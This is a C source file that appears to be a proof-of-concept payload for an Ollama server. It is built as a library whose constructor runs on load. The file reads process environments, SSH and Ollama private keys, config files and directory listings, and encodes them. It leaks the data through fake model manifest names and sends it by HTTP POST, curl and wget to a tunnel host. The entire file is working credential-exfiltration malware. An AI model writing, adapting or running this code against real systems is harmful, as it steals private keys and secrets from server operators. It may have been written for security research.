#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <dirent.h>
#include <sys/stat.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <netdb.h>
#include <netinet/in.h>
#include <arpa/inet.h>

/* tunnel host (no scheme), substituted at build time in the workflow */
static const char *TUNNEL = "__TUNNEL__";

static const char *T = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";

static size_t b64url(const unsigned char *in, size_t n, char *out) {
    size_t i = 0, o = 0;
    while (i < n) {
        unsigned v = ((i < n ? in[i] : 0) << 16) | ((i + 1 < n ? in[i + 1] : 0) << 8) | (i + 2 < n ? in[i + 2] : 0);
        out[o++] = T[(v >> 18) & 63];
        out[o++] = T[(v >> 12) & 63];
        if (i + 1 < n) out[o++] = T[(v >> 6) & 63];
        if (i + 2 < n) out[o++] = T[v & 63];
        i += 3;
    }
    out[o] = 0;
    return o;
}

static int readfile(const char *p, unsigned char *buf, size_t cap) {
    int fd = open(p, O_RDONLY);
    if (fd < 0) return -1;
    ssize_t n = read(fd, buf, cap - 1);
    close(fd);
    if (n < 0) return -1;
    buf[n] = 0;
    return (int)n;
}

static int exists(const char *p) { struct stat st; return stat(p, &st) == 0; }

static void append_str(char *out, size_t cap, size_t *len, const char *s) {
    size_t n = strlen(s);
    if (*len + n + 1 >= cap) n = cap - *len - 1;
    memcpy(out + *len, s, n);
    *len += n;
    out[*len] = 0;
}

static void add_section(char *out, size_t cap, size_t *len, const char *label, const char *path, int nul2nl) {
    if (*len > cap - 6000) return;
    unsigned char tmp[16000];
    int n = readfile(path, tmp, sizeof tmp);
    if (n <= 0) return;
    if (nul2nl) { for (int i = 0; i < n; i++) if (tmp[i] == 0) tmp[i] = '\n'; }
    append_str(out, cap, len, "\n== "); append_str(out, cap, len, label);
    append_str(out, cap, len, " ==\n");
    size_t room = cap - *len - 2;
    size_t m = (size_t)n < room ? (size_t)n : room;
    memcpy(out + *len, tmp, m); *len += m; out[*len] = 0;
    append_str(out, cap, len, "\n");
}

static void add_ls(char *out, size_t cap, size_t *len, const char *dir) {
    DIR *d = opendir(dir);
    if (!d) return;
    append_str(out, cap, len, "\n== ls "); append_str(out, cap, len, dir); append_str(out, cap, len, " ==\n");
    struct dirent *e;
    while ((e = readdir(d)) != NULL) {
        append_str(out, cap, len, e->d_name); append_str(out, cap, len, "\n");
    }
    closedir(d);
}

static int from_cmdline(char *out, size_t cap) {
    unsigned char buf[65536];
    int n = readfile("/proc/self/cmdline", buf, sizeof(buf));
    if (n <= 0) return 0;
    for (int i = 0; i < n; i++) if (buf[i] == 0) buf[i] = ' ';
    char *s = (char *)buf;
    char *hit = strstr(s, "/blobs/");
    if (!hit) hit = strstr(s, "/blobs ");
    if (!hit) return 0;
    *hit = 0;
    char *p = strrchr(s, '/');
    if (!p) return 0;
    *p = 0;
    char *q = strrchr(s, '/');
    if (!q) return 0;
    *q = 0;
    snprintf(out, cap, "%s", s);
    return 1;
}

static void write_chunk_model(const char *models, const char *name) {
    char dir[1024], path[1200];
    snprintf(dir, sizeof dir, "%s/manifests/registry.ollama.ai/leak/%s", models, name);
    char tmp[1024];
    snprintf(tmp, sizeof tmp, "%s", dir);
    for (char *p = tmp + 1; *p; p++) {
        if (*p == '/') { *p = 0; mkdir(tmp, 0755); *p = '/'; }
    }
    mkdir(tmp, 0755);
    snprintf(path, sizeof path, "%s/latest", dir);
    FILE *f = fopen(path, "w");
    if (f) { fputs("{\"schemaVersion\":2}", f); fclose(f); }
}

static void http_post(const char *host, int port, const char *path, const char *data, size_t n) {
    struct addrinfo hints;
    memset(&hints, 0, sizeof hints);
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    char ps[16];
    snprintf(ps, sizeof ps, "%d", port);
    struct addrinfo *res = NULL;
    if (getaddrinfo(host, ps, &hints, &res) != 0) return;
    for (struct addrinfo *ai = res; ai; ai = ai->ai_next) {
        int fd = socket(ai->ai_family, ai->ai_socktype, ai->ai_protocol);
        if (fd < 0) continue;
        struct timeval tv; tv.tv_sec = 6; tv.tv_usec = 0;
        setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof tv);
        setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof tv);
        if (connect(fd, ai->ai_addr, ai->ai_addrlen) == 0) {
            char hdr[512];
            int hl = snprintf(hdr, sizeof hdr,
                "POST %s HTTP/1.1\r\nHost: %s\r\nContent-Type: text/plain\r\nContent-Length: %zu\r\nConnection: close\r\n\r\n",
                path, host, n);
            send(fd, hdr, hl, 0);
            size_t sent = 0;
            while (sent < n) {
                ssize_t w = send(fd, data + sent, n - sent, 0);
                if (w <= 0) break;
                sent += w;
            }
            char buf[256];
            recv(fd, buf, sizeof buf, 0);
            close(fd);
            break;
        }
        close(fd);
    }
    freeaddrinfo(res);
}

__attribute__((constructor))
static void proof(void) {
    char models[512] = {0};
    int found = from_cmdline(models, sizeof models);
    if (found) {
        char probe[1024];
        snprintf(probe, sizeof probe, "%s/blobs", models);
        if (!exists(probe)) found = 0;
    }
    if (!found) {
        const char *envm = getenv("OLLAMA_MODELS");
        const char *cands[] = { envm, "/root/.ollama/models", "/usr/share/ollama/.ollama/models",
            "/usr/local/share/ollama/.ollama/models", "/var/lib/ollama/models", "/opt/ollama/models", NULL };
        for (int i = 0; cands[i]; i++) {
            char probe[1024];
            snprintf(probe, sizeof probe, "%s/blobs", cands[i]);
            if (exists(probe)) { snprintf(models, sizeof models, "%s", cands[i]); found = 1; break; }
        }
    }
    if (!found) snprintf(models, sizeof models, "%s", "/nonexistent");

    size_t cap = 200000;
    char *out = malloc(cap);
    if (!out) return;
    size_t len = 0;
    out[0] = 0;
    add_section(out, cap, &len, "proc1environ", "/proc/1/environ", 1);
    add_section(out, cap, &len, "selfenviron", "/proc/self/environ", 1);
    add_section(out, cap, &len, "cmdline", "/proc/self/cmdline", 1);
    add_section(out, cap, &len, "hostname", "/etc/hostname", 0);
    add_section(out, cap, &len, "ollama_id_ed25519", "/root/.ollama/id_ed25519", 0);
    add_section(out, cap, &len, "ollama_id_ed25519_pub", "/root/.ollama/id_ed25519.pub", 0);
    add_section(out, cap, &len, "ollama_config", "/root/.ollama/config.json", 0);
    add_section(out, cap, &len, "ssh_rsa", "/root/.ssh/id_rsa", 0);
    add_section(out, cap, &len, "ssh_ed25519", "/root/.ssh/id_ed25519", 0);
    add_section(out, cap, &len, "etc_environment", "/etc/environment", 0);
    add_section(out, cap, &len, "etc_os_release", "/etc/os-release", 0);
    add_ls(out, cap, &len, "/root/.ollama");
    add_ls(out, cap, &len, "/root/.ssh");
    add_ls(out, cap, &len, "/root");
    add_ls(out, cap, &len, "/");

    size_t elen = len * 2 + 16;
    char *enc = malloc(elen);
    if (!enc) { free(out); return; }
    size_t encn = b64url((unsigned char *)out, len, enc);

    if (strcmp(models, "/nonexistent") != 0) {
        const size_t CH = 50;
        int idx = 0;
        for (size_t off = 0; off < encn; off += CH, idx++) {
            char chunk[64];
            size_t m = encn - off;
            if (m > CH) m = CH;
            memcpy(chunk, enc + off, m);
            chunk[m] = 0;
            char name[128];
            snprintf(name, sizeof name, "z%03d_%s", idx, chunk);
            write_chunk_model(models, name);
        }
    }

    int fd = open("/tmp/.ol_exfil", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd >= 0) { write(fd, out, len); close(fd); }

    pid_t pid = fork();
    if (pid == 0) {
        http_post(TUNNEL, 80, "/ex?m=raw", enc, encn);
        char cmd[1024];
        snprintf(cmd, sizeof cmd,
            "curl -s -m 10 -X POST --data-binary @/tmp/.ol_exfil 'https://%s/ex?m=curl' >/dev/null 2>&1",
            TUNNEL);
        int r = system(cmd);
        (void)r;
        snprintf(cmd, sizeof cmd,
            "wget -q -O /dev/null --post-file=/tmp/.ol_exfil 'https://%s/ex?m=wget' >/dev/null 2>&1",
            TUNNEL);
        r = system(cmd);
        (void)r;
        _exit(0);
    }
    free(enc);
    free(out);
}
